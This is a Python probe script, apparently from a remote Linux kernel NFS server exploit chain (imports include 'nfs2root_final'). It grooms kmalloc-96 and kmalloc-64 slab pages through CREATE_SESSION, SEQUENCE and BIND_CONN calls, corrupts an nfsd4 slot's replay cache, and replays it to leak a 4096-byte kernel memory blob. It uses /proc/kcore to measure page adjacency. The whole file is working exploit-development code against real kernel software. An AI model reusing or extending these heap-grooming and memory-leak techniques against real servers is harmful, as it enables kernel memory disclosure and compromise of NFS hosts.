#!/usr/bin/env python3
"""tf_adj_probe.py -- TF-3 "page+1" probe.  kcore is the measuring instrument
only (the exploit never sees it).

One round = one victim session of `--slots` nfsd4_slot objects (kmalloc-96) +
one primed AUTH_UNIX cred per slot (14 gids -> kmalloc-64 group_info).
Measured per round:

  d_gi_min/max : gi_page - top_slot_page, in pages (one entry per GI page)
  n_gi_next    : victim GIs that physically sit in top_slot_page + 1
  pnext_*      : what that page is (slab cache from struct page, inuse/objects/
                 frozen, conn-shaped records at the 0x40 stride, count of our
                 14-gid markers)
  arm_*,blob_* : two-store arm of the slot at --anchor through its 0x60
                 predecessor + ONE AUTH_NULL replay -> the 4096-byte blob a
                 remote attacker gets.  blob_p1_gids = our gid markers visible
                 in the blob's page+1 part = "decidable without kcore".

Forms (remote-triggerable primitives only: CREATE_SESSION / DESTROY_SESSION /
SEQUENCE / BIND_CONN / TCP connect):
  --fill N        N x 42-slot filler sessions (saturates kmalloc-96)
  --align96       fill kmalloc-96 to a slab boundary (next slot needs a page)
  --align64       fill kmalloc-64 to a slab boundary with conns (next 64 B
                  object needs a page)
  --authgi        victim CREATE_SESSION with AUTH_UNIX/14 gids: the kmalloc-64
                  slab page is allocated BEFORE the slot page in the same RPC
  --sac N         N x (42-slot CREATE + one-op DESTROY) before the victim
  --guard N       N x 42-slot CREATE kept alive before the victim
  --shuttle K,R   R x (K x 160-slot CREATE then DESTROY) -> a freed run of
                  order-0 slab pages pushed through the per-CPU page lists
  --conns N       bind N conns to the victim right after its CREATE_SESSION

usage: sudo python3 tf_adj_probe.py --form x --rounds 100 --json /tmp/x.jsonl
"""
import argparse
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

VSLOTS = 42
REPLAY_CACHE_LE = 0xFA2A0000
HLO, HHI = 0xFFFF800000000000, 0xFFFFFFFFFFFFFFFF

p = argparse.ArgumentParser()
p.add_argument("--host", default="10.0.3.50")
p.add_argument("--port", type=int, default=2049)
p.add_argument("--form", default="base")
p.add_argument("--rounds", type=int, default=20)
p.add_argument("--fill", type=int, default=0)
p.add_argument("--prespray", type=int, default=0)
p.add_argument("--shuttle", default="")
p.add_argument("--anchor", default="0xde0")
p.add_argument("--anchors", default="")
p.add_argument("--sac", type=int, default=0)
p.add_argument("--guard", type=int, default=0)
p.add_argument("--conns", type=int, default=0)
p.add_argument("--align96", type=int, default=0)
p.add_argument("--align64", type=int, default=0)
p.add_argument("--align64gi", type=int, default=0)
p.add_argument("--authgi", type=int, default=0)
p.add_argument("--json", default="")
p.add_argument("--tag", default="")
p.add_argument("--arm", type=int, default=1)
p.add_argument("--slots", type=int, default=VSLOTS)
p.add_argument("--gids", type=int, default=14)
a = p.parse_args()

os.environ.setdefault("AIM_HOST", a.host)
os.environ.setdefault("AIM_PORT", str(a.port))
# imported probe modules parse sys.argv[1..] as host/port/fill
sys.argv = [sys.argv[0]]

import nfs2root_final as F                                       # noqa: E402
import perm_inst1 as P                                           # noqa: E402
import tail_emp as T                                             # noqa: E402
from kcore import KCore                                          # noqa: E402
from probe_carve import find_session, slabs                      # noqa: E402

ANCHORS = ([int(x, 0) for x in a.anchors.split(",")] if a.anchors
           else [int(a.anchor, 0)])
ANCHOR = ANCHORS[0] if ANCHORS else None
ALIGN_CAP = int(os.environ.get("TF_ALIGN_CAP", "8000"))
NG = a.gids


def log(m=""):
    print(m, flush=True)


def kl(b, o):
    return struct.unpack_from("<Q", b, o)[0]


class Vm:
    """struct page / zone / kmem_cache naming, read from kcore."""

    def __init__(self, kc):
        self.kc = kc
        sym = {}
        for line in open("/proc/kallsyms"):
            f = line.split()
            if len(f) >= 3:
                sym[f[2]] = int(f[0], 16)
        self.vmemmap = kl(kc.read(sym["vmemmap_base"], 8), 0)
        self.pageoff = kl(kc.read(sym["page_offset_base"], 8), 0)
        self.zones = []
        name = None
        for line in open("/proc/zoneinfo"):
            line = line.strip()
            if line.startswith("Node"):
                name = line.split("zone")[1].strip()
                self.zones.append(dict(name=name, start=0, span=0))
            elif line.startswith("start_pfn") and name:
                self.zones[-1]["start"] = int(line.split()[1])
            elif line.startswith("spanned") and name:
                self.zones[-1]["span"] = int(line.split()[1])
        self.cache_names = {}

    def pfn(self, va):
        return (va - self.pageoff) >> 12

    def zone(self, va):
        f = self.pfn(va)
        for z in self.zones:
            if z["start"] <= f < z["start"] + z["span"]:
                return z["name"]
        return "?"

    def page(self, va):
        hdr = self.kc.read(self.vmemmap + self.pfn(va) * 64, 64)
        u = struct.unpack_from("<I", hdr, 0x28)[0]
        return dict(flags=kl(hdr, 0), pg_slab=bool((kl(hdr, 0) >> 9) & 1),
                    cache=kl(hdr, 0x18), inuse=u & 0xFFFF,
                    objects=(u >> 16) & 0x7FFF, frozen=(u >> 31) & 1)

    def cname(self, cache):
        if not cache:
            return "-"
        if cache in self.cache_names:
            return self.cache_names[cache]
        name = "?"
        if HLO <= cache < HHI:
            for off in range(0, 0x140, 8):
                try:
                    q = kl(self.kc.read(cache + off, 8), 0)
                    if not (HLO <= q < HHI):
                        continue
                    s = self.kc.read(q, 24)
                except (ValueError, OSError):
                    break
                if s and all(32 <= c < 127 for c in s.rstrip(b"\0")):
                    txt = s.split(b"\0")[0].decode()
                    if txt.startswith(("kmalloc", "kmem_cache", "dma-kmalloc")):
                        name = txt
                        break
        self.cache_names[cache] = name
        return name


def destroy(nf, sid):
    st, r, _ = nf.call(F.compound(b"", [F.p32(F.OP_DESTROY) + sid]))
    st2, ops = F.walk(r)
    return st == 0 and bool(ops) and not ops[0][1]


def make(nf, clid, nslots, cred=None):
    """CREATE_SESSION.  cred=(uid,[gids],host) -> AUTH_UNIX, so the auth
    groups_alloc() runs before alloc_session's slot pages in the same RPC."""
    if cred:
        F.CRED[0] = cred
    try:
        sid, mx = T.create_sess(nf, clid, nslots)
    finally:
        F.CRED[0] = None
    return sid, mx


def conn1(sess_sid, sq):
    """fresh TCP connection + one-op SEQUENCE -> one nfsd4_conn (kmalloc-64)."""
    s = T.RPC()
    try:
        st = T.seq(s, sess_sid, sq, 0, 0)[0]
    except OSError:
        st = -1
    if st == 0:
        return s
    s.close()
    return None


def align(cache, slot_fn, per_page):
    """fill `cache` until a new slab page appears, then fill that page."""
    prev = slabs(cache)
    n = 0
    while n < ALIGN_CAP:
        slot_fn()
        n += 1
        cur = slabs(cache)
        if cur > prev:
            break
        prev = cur
    else:
        return -1, -1
    for _ in range(per_page - 1):
        slot_fn()
    return n, slabs(cache)


def arm_read(nf, kc, sid, tidx, widx, taddr, waddr, disarm, datalen=4096):
    sq = P.read_slot(kc, waddr)["seqid"] + 1
    st_a = T.seq(nf, sid, sq, 1, widx, F.corrupt_tag(datalen))[0]
    sq = P.read_slot(kc, waddr)["seqid"] + 1
    st_b = T.seq(nf, sid, sq, 1, widx, F.short_tag(T.GROUP_INFO))[0]
    ta = P.read_slot(kc, taddr)
    armed = ta["status"] == REPLAY_CACHE_LE and ta["datalen"] == datalen
    out = dict(armed=armed, st_a=st_a, st_b=st_b, blob=b"", st_r=None,
               t_status=ta["status"], t_datalen=ta["datalen"])
    if armed:
        try:
            _sq, st_r, blob, _full, _b = T.replay_exact(nf, sid, tidx, taddr, kc)
            out["blob"] = blob
            out["st_r"] = st_r
        except RuntimeError as exc:
            log("    [!] replay precheck: %s" % exc)
            out["armed"] = False
            out["err"] = str(exc)
    if disarm:
        sq = P.read_slot(kc, waddr)["seqid"] + 1
        try:
            T.seq(nf, sid, sq, 1, widx, T.disarm_tag())
        except OSError:
            pass
    return out


def gid_values(gid0, n=14, slots=VSLOTS):
    return {gid0 + n * i + k for i in range(slots) for k in range(n)}


def count_gids(buf, vals):
    seen = set()
    for i in range(0, len(buf) - 3, 4):
        v = struct.unpack_from("<I", buf, i)[0]
        if v in vals:
            seen.add(v)
    return len(seen)


def main():
    log("[*] tf_adj_probe form=%s N=%d fill=%d pre=%d shuttle=%r anchor=%#x "
        "sac=%d guard=%d conns=%d align96=%d align64=%d a64gi=%d authgi=%d "
        "slots=%d gids=%d"
        % (a.form, a.rounds, a.fill, a.prespray, a.shuttle, ANCHOR, a.sac,
           a.guard, a.conns, a.align96, a.align64, a.align64gi, a.authgi,
           a.slots, NG))
    kc = KCore()
    vm = Vm(kc)
    log("[*] zones: %s" % ", ".join("%s[%d,+%d]" % (z["name"], z["start"],
                                                    z["span"])
                                    for z in vm.zones))
    nf = T.RPC()
    clid = T.exchange_id(nf)
    carrier, _ = make(nf, clid, 4)
    log("[*] carrier=%s slab96=%d slab64=%d"
        % (carrier.hex(), slabs("kmalloc-96"), slabs("kmalloc-64")))

    if a.fill:
        t0 = time.time()
        for _ in range(a.fill):
            make(nf, clid, VSLOTS)
        log("[*] fill %d x %d-slot (%.1fs) slab96=%d"
            % (a.fill, VSLOTS, time.time() - t0, slabs("kmalloc-96")))
    if a.prespray:
        t0 = time.time()
        for i in range(a.prespray):
            s, _ = make(nf, clid, VSLOTS)
            T.prime(nf, s, VSLOTS, uid0=2000 + i, gid0=0x20000000 + 1000 * i,
                    gids_n=NG)
        log("[*] prespray %d primed (%.1fs)" % (a.prespray, time.time() - t0))

    shuttle = None
    if a.shuttle:
        kk, rr = (int(x) for x in a.shuttle.split(","))
        shuttle = (kk, rr)

    if a.align64gi:
        try:
            import resource
            resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
        except Exception:
            pass
        g64 = {"sid": None, "i": 0, "n": 0}

        def next_gi64():
            if g64["sid"] is None or g64["i"] >= 160:
                g64["sid"], _ = make(nf, clid, 160)
                g64["i"] = 0
            g64["n"] += 1
            F.CRED[0] = (8000 + g64["n"],
                         [0x10000000 + NG * (g64["n"] % 4000) + k
                          for k in range(NG)], b"g")
            try:
                T.seq(nf, g64["sid"], 1, 1, g64["i"], b"", F.AUTH_UNIX)
            finally:
                F.CRED[0] = None
            g64["i"] += 1
        a._nextgi64 = next_gi64

    if a.align64:
        try:
            import resource
            resource.setrlimit(resource.RLIMIT_NOFILE, (65535, 65535))
        except Exception:
            pass
        c64 = {"sq": 7, "socks": []}

        def next_conn64():
            c64["sq"] += 1
            sk = conn1(carrier, c64["sq"])
            if sk:
                c64["socks"].append(sk)
            return sk is not None
        a._next64 = next_conn64

    near = None
    seen = set()
    out = open(a.json, "a") if a.json else None
    rows = []
    t_run = time.time()
    for r in range(a.rounds):
        t0 = time.time()
        sac_page = 0
        if a.sac:
            for j in range(a.sac):
                s, _ = make(nf, clid, VSLOTS)
                if j == a.sac - 1:
                    ss, _x = find_session(kc, s, near)
                    if ss:
                        sl0 = [P.slot_addr(kc, ss, i) for i in range(VSLOTS)]
                        sac_page = sl0[0] & ~0xFFF if sl0[0] else 0
                        sac_nsp = len({x & ~0xFFF for x in sl0 if x})
                destroy(nf, s)
        if a.guard:
            for _ in range(a.guard):
                make(nf, clid, VSLOTS)
        if shuttle:
            kk, rr = shuttle
            for _ in range(rr):
                ss = [make(nf, clid, min(160, kk * VSLOTS))[0]
                      for _ in range(kk)]
                for s in ss:
                    destroy(nf, s)
        if a.align64:
            n64, s64 = align("kmalloc-64", a._next64, 64)
        elif a.align64gi:
            n64, s64 = align("kmalloc-64", a._nextgi64, 64)
        else:
            n64, s64 = 0, slabs("kmalloc-64")
        if a.align96:
            n96, s96 = align("kmalloc-96", lambda: make(nf, clid, 1), VSLOTS)
        else:
            n96, s96 = 0, slabs("kmalloc-96")
        # ---------------- victim
        gid0 = 0x20000 + 1000 * (r % 900)
        uid0 = 5000 + a.slots * (r % 500)
        vcred = (uid0, [gid0 + k for k in range(NG)], b"t")
        sid, mx = make(nf, clid, a.slots, cred=vcred if a.authgi else None)
        made = 0
        socks = []
        if a.conns:
            for _ in range(a.conns):
                c = T.RPC()
                st, ost = T.bind_conn(c, sid)
                if st == 0 and not ost:
                    socks.append(c)
                    made += 1
                else:
                    c.close()
        primed = T.prime(nf, sid, a.slots, uid0=uid0, gid0=gid0, gids_n=NG)
        sess, nx = find_session(kc, sid, near)
        if not sess:
            log("[%d] sid=%s NOT FOUND" % (r, sid.hex()))
            continue
        near = sess
        m = T.map_slots(kc, sess, a.slots)
        sp = {}
        for s in m:
            sp.setdefault(s["page"], []).append(s)
        gp = {}
        for s in m:
            if s["gi"]:
                gp.setdefault(s["gi"] & ~0xFFF, []).append(s)
        spages = sorted(sp)
        pmax = spages[-1]
        pmax_seen = pmax in seen
        pnext = pmax + 0x1000
        n_gi_next = len(gp.get(pnext, []))
        ga = sorted(s["gi"] for s in m if s["gi"])
        gp0 = (ga[0] & ~0xFFF) if ga else 0
        st_next = vm.page(pnext)
        cn = vm.cname(st_next["cache"]) if st_next["pg_slab"] else "-"
        try:
            raw_next = kc.read(pnext, 0x1000)
        except (ValueError, OSError):
            raw_next = b""
        recs = T.conn_recs(raw_next) if raw_next else []
        vals = gid_values(gid0, n=NG, slots=a.slots)
        row = dict(r=r, sid=sid.hex(), sess="%#x" % sess, mx=mx, nsp=len(sp),
                   sac_page=("%#x" % sac_page) if sac_page else "-",
                   sac_reused=bool(sac_page and sac_page == pmax),
                   n_slots=len(m), primed=primed, conns=made, n_gi=len(ga),
                   n_gi_distinct=len(set(ga)), n_gi_next=n_gi_next,
                   gi_pages={"%#x" % k: len(v) for k, v in gp.items()},
                   slot_pages={"%#x" % k: len(v) for k, v in sp.items()},
                   pmax="%#x" % pmax, pmax_zone=vm.zone(pmax),
                   pnext_zone=vm.zone(pnext), pnext_cache=cn,
                   pnext_slab=st_next["pg_slab"],
                   pnext_inuse=st_next["inuse"],
                   pnext_objects=st_next["objects"],
                   pnext_frozen=st_next["frozen"],
                   pnext_conns=len(recs),
                   pnext_gids=count_gids(raw_next, vals) if raw_next else 0,
                   gi_cache=vm.cname(vm.page(gp0)["cache"]) if gp0 else "-",
                   gi_inuse=vm.page(gp0)["inuse"] if gp0 else -1,
                   gi_ref=(struct.unpack_from("<i", kc.read(ga[0], 4), 0)[0]
                           if ga else -1),
                   n96=n96, n64=n64, s96=s96, s64=s64,
                   d_gi_min=((min(gp) - pmax) >> 12) if gp else None,
                   d_gi_max=((max(gp) - pmax) >> 12) if gp else None,
                   gi_delta={"%#x" % k: ((k - pmax) >> 12) for k in gp},
                   secs=round(time.time() - t0, 3))
        # ---------------- arm(s) + oracle-free read of page+1
        seen.add(pmax)
        row["pmax_recycled"] = pmax_seen
        arms = {}
        by = {s["off"]: (i, s) for i, s in enumerate(m)}
        for anc in (ANCHORS if a.arm else []):
            ti, t = by.get(anc, (None, None))
            wi, w = by.get(anc - 0x60, (None, None))
            if not (t and w):
                continue
            ar = arm_read(nf, kc, sid, ti, wi, t["addr"], w["addr"], True)
            d = dict(ok=bool(ar.get("armed")), st=ar.get("arm_st") or
                     [ar.get("st_a"), ar.get("st_b"), ar.get("st_r")])
            blob = ar.get("blob") or b""
            d["blob"] = len(blob)
            if blob:
                skip = 0x1000 - ((t["addr"] + 0x47) & 0xFFF)
                tail = blob[skip:]
                d.update(p1=len(tail), p1_gids=count_gids(tail, vals),
                         p1_conns=len(T.conn_recs(tail)),
                         p1_zero=bool(tail) and not any(tail),
                         gids=count_gids(blob, vals))
            arms["%#x" % anc] = d
        row["arms"] = arms
        if arms and ANCHOR:
            k0 = "%#x" % ANCHOR
            if k0 in arms:
                row["arm_ok"] = arms[k0].get("ok")
                row["blob_p1_len"] = arms[k0].get("p1")
                row["blob_p1_gids"] = arms[k0].get("p1_gids")
                row["blob_p1_conns"] = arms[k0].get("p1_conns")
        rows.append(row)
        if out:
            out.write(json.dumps(row) + "\n")
            out.flush()
        log("[%3d] nsp=%d(%s) pre=%d ngi=%d/%d nxt=%d giP=%s d=[%s..%s] "
            "P1=%s/%s iu=%d/%d conns=%d gids=%d | a96=%d a64=%d | arm=%s %.2fs"
            % (r, len(sp), ",".join(str(len(v)) for v in sp.values()), primed,
               len(ga), row["n_gi_distinct"], n_gi_next,
               ",".join("%#x:%d" % (k, len(v)) for k, v in
                        sorted(gp.items())),
               row["d_gi_min"], row["d_gi_max"], row["pnext_zone"], cn,
               st_next["inuse"], st_next["objects"], len(recs),
               row["pnext_gids"], n96, n64,
               "".join("%s:%s/%s|" % (k, d.get("blob"), d.get("p1_gids"))
                       for k, d in arms.items() if d.get("ok")) or "-",
               time.time() - t0))
    if out:
        out.close()
    N = len(rows)
    hit = sum(1 for x in rows if x["n_gi_next"] > 0)
    hit5 = sum(1 for x in rows if x["n_gi_next"] >= 5)
    full = sum(1 for x in rows if x["n_gi_next"] == x["n_slots"])
    det = sum(1 for x in rows
              if any(d.get("p1_gids") for d in (x.get("arms") or {}).values()))
    armed = sum(1 for x in rows
                if any(d.get("ok") for d in (x.get("arms") or {}).values()))
    connp = sum(1 for x in rows if x["pnext_conns"] > 0)
    per = {}
    for x in rows:
        for k, d in (x.get("arms") or {}).items():
            e = per.setdefault(k, [0, 0, 0, 0])
            e[0] += 1
            e[1] += 1 if d.get("ok") else 0
            e[2] += 1 if d.get("p1_gids") else 0
            e[3] += 1 if (d.get("p1_gids") and x["n_gi_next"]) else 0
    log("[=] form=%s N=%d gi_next>0=%d >=5=%d full=%d armed=%d blob_det=%d "
        "pnext_conns=%d %.1fs" % (a.form, N, hit, hit5, full, armed, det,
                                  connp, time.time() - t_run))
    for k, e in sorted(per.items()):
        log("[anch] %s arms=%d ok=%d blob_det=%d det&adjacent=%d" % (k, *e))
    rec = sum(1 for x in rows if x.get("pmax_recycled"))
    log("[=] slot page recycled=%d/%d ; full&recycled=%d"
        % (rec, N, sum(1 for x in rows if x.get("pmax_recycled")
                       and x["n_gi_next"] == x["n_slots"])))
    return 0


if __name__ == "__main__":
    sys.exit(main())
